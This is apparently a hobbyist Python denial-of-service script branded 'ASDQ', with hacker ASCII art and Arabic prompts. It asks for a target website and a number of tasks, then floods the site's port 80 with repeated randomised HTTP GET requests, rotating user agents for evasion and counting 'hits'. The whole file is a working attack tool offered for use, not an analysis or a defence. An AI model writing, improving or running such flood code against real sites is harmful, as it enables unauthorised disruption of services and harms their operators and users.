import socket
import asyncio
import time
import random
import sys
import os

# --- EXCLUSIVE RIGHTS ---
# THIS TOOL IS OWNED BY THE CREATOR: ASDQ (Hacker Rights)
# TikTok Exploitation Key: zwyl 

# Global Settings
TARGET_PORT = 80 
KEEP_ALIVE_INTERVAL = 0.3 

# ANSI Colors Codes
GREEN = '\033[92m'
RED = '\033[91m'
BLUE = '\033[94m'
CYAN = '\033[96m'
BOLD = '\033[1m'
RESET = '\033[0m'

# User Agents for Evasion
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 15_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36'
]

RANDOM_PATHS = ['/', '/login', '/api', '/search', '/index.php', '/wp-admin']
global_attack_counter = 0
global_ip = ""

# Professional Hacker Interface with ASDQ and zwyl integration
HACKER_FACE = f"""
{CYAN}{BOLD}
      .---.        .-----------.
     /     \      /  %%%%%%%%%  \\
    |  \ /  |    |  %%%%%%%%%%%  |
    |   |   |    |  %% {RED}zwyl{CYAN} %%  |
    |  / \  |    |  %%%%%%%%%%%  |
     \     /      \  %%%%%%%%%  /
      '---'        '-----------'
{RESET}
{RED}{BOLD}
    [---< ABSOLUTE POWER BY: ASDQ >---]
    [---< TIKTOK KEY: zwyl >---]
{RESET}
"""

# Mr. Robot ASCII Art (Simplified Mask) for secondary display
MR_ROBOT_ART = f"""
{GREEN}
      ___
     /   \\
    | (*) |
     \ / /
      |_| 
      | |
      |_|
   -- fSociety --
{RESET}
"""

# الرسمة المطلوبة (مع إضافة اللون الأخضر)
CUSTOM_ART = f"""
{GREEN}{BOLD}
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡠⠤⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡴⠁⠀⡰⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢀⡎⢀⠀⠀⠁⠀⠀⠀⠀⠀⠀⠀
⣀⠀⠀⠀⠀⠀⠀⡠⠬⡡⠬⡋⠀⡄⠀⠀⠀⠀⠀⠀⠀
⡀⠁⠢⡀⠀⠀⢰⠠⢷⠰⠆⡅⠀⡇⠀⠀⠀⣀⠔⠂⡂
⠱⡀⠀⠈⠒⢄⡸⡑⠊⢒⣂⣦⠄⢃⢀⠔⠈⠀⠀⡰⠁
⠀⠱⡀⠀⠀⡰⣁⣼⡿⡿⢿⠃⠠⠚⠁⠀⠀⢀⠜⠀⠀
⠀⠀⠐⢄⠜⠀⠈⠓⠒⠈⠁⠀⠀⠀⠀⠀⡰⠃⠀⠀⠀
⠀⠀⢀⠊⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠾⡀⠀⠀⠀⠀
⠀⠀⢸⣄⠀⠀⡀⠀⠀⠀⠀⠀⠀⠀⠀⣀⡇⠀⠀⠀⠀
⠀⠀⠸⢸⣳⠦⣍⣁⣀⣀⣀⣀⣠⠴⠚⠁⠇⠀⠀⠀⠀
⠀⠀⠀⢳⣿⠄⠸⠢⠍⠉⠉⠀⠀⡠⢒⠎⠀⠀⠀⠀⠀
⠀⠀⠀⠣⣀⠁⠒⡤⠤⢤⠀⠀⠐⠙⡇⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠣⡀⡼⠀⠀⠈⠱⡒⠂⡸⠁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢒⠁⠀⠀⠀⠀⠀⠀⠀
{RESET}
"""

def get_headers(host):
    headers = {
        'User-Agent': random.choice(USER_AGENTS),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Referer': f"http://{host}/{random.randint(1, 999)}",
        'Connection': 'keep-alive'
    }
    return "".join([f"{k}: {v}\r\n" for k, v in headers.items()])

async def attack_task(host):
    global global_attack_counter
    request = (f"GET {random.choice(RANDOM_PATHS)}?{random.randint(1, 99999)} HTTP/1.1\r\n"
               f"Host: {host}\r\n{get_headers(host)}\r\n").encode()
    
    while True:
        try:
            reader, writer = await asyncio.open_connection(global_ip, TARGET_PORT)
            writer.write(request)
            await writer.drain()
            writer.close()
            await writer.wait_closed()
            global_attack_counter += 1
        except:
            pass
        await asyncio.sleep(KEEP_ALIVE_INTERVAL)

async def monitor():
    while True:
        sys.stdout.write(f"\r{GREEN}{BOLD}[ACTIVE] Total Hits: {global_attack_counter} | Power: HIGH{RESET}")
        sys.stdout.flush()
        await asyncio.sleep(1)

def run_tool():
    global global_ip
    
    # الإدراج المطلوب: عرض الرسمة أولاً وقبل مسح الشاشة
    print(CUSTOM_ART)
    
    os.system('clear' if os.name != 'nt' else 'cls')
    
    # إعادة عرض الرسمة بعد المسح لضمان ثباتها
    print(CUSTOM_ART)
    
    # عرض العناصر الأصلية الأخرى
    print(HACKER_FACE)
    print(MR_ROBOT_ART)
    
    # التفاعل المطلوب من الصانع
    print(f"{GREEN}" + "="*50)
    target_host = input("[?] اختار الموقع (مثلاً: targetsite.com): ")
    try:
        power_input = input("[?] اختار القوة (عدد المهام - افتراضي 1000): ")
        num_tasks = int(power_input) if power_input else 1000
    except:
        num_tasks = 1000
    print("="*50 + f"{RESET}")

    try:
        global_ip = socket.gethostbyname(target_host)
    except:
        print(f"{RED}{BOLD}[!] خطأ: لا يمكن العثور على الموقع.{RESET}")
        return

    print(f"{BLUE}[*] Target IP: {global_ip}{RESET}")
    print(f"{BLUE}[*] Launching {num_tasks} tasks for CREATOR: ASDQ | KEY: zwyl{RESET}")
    print(f"{RED}{BOLD}--- ATTACK COMMENCED ---{RESET}")
    
    loop = asyncio.get_event_loop()
    tasks = [attack_task(target_host) for _ in range(num_tasks)]
    tasks.append(monitor())
    
    try:
        loop.run_until_complete(asyncio.gather(*tasks))
    except KeyboardInterrupt:
        print(f"\n\n{RED}{BOLD}[!] تم الإيقاف بواسطة ASDQ.{RESET}")

if __name__ == "__main__":
    run_tool()
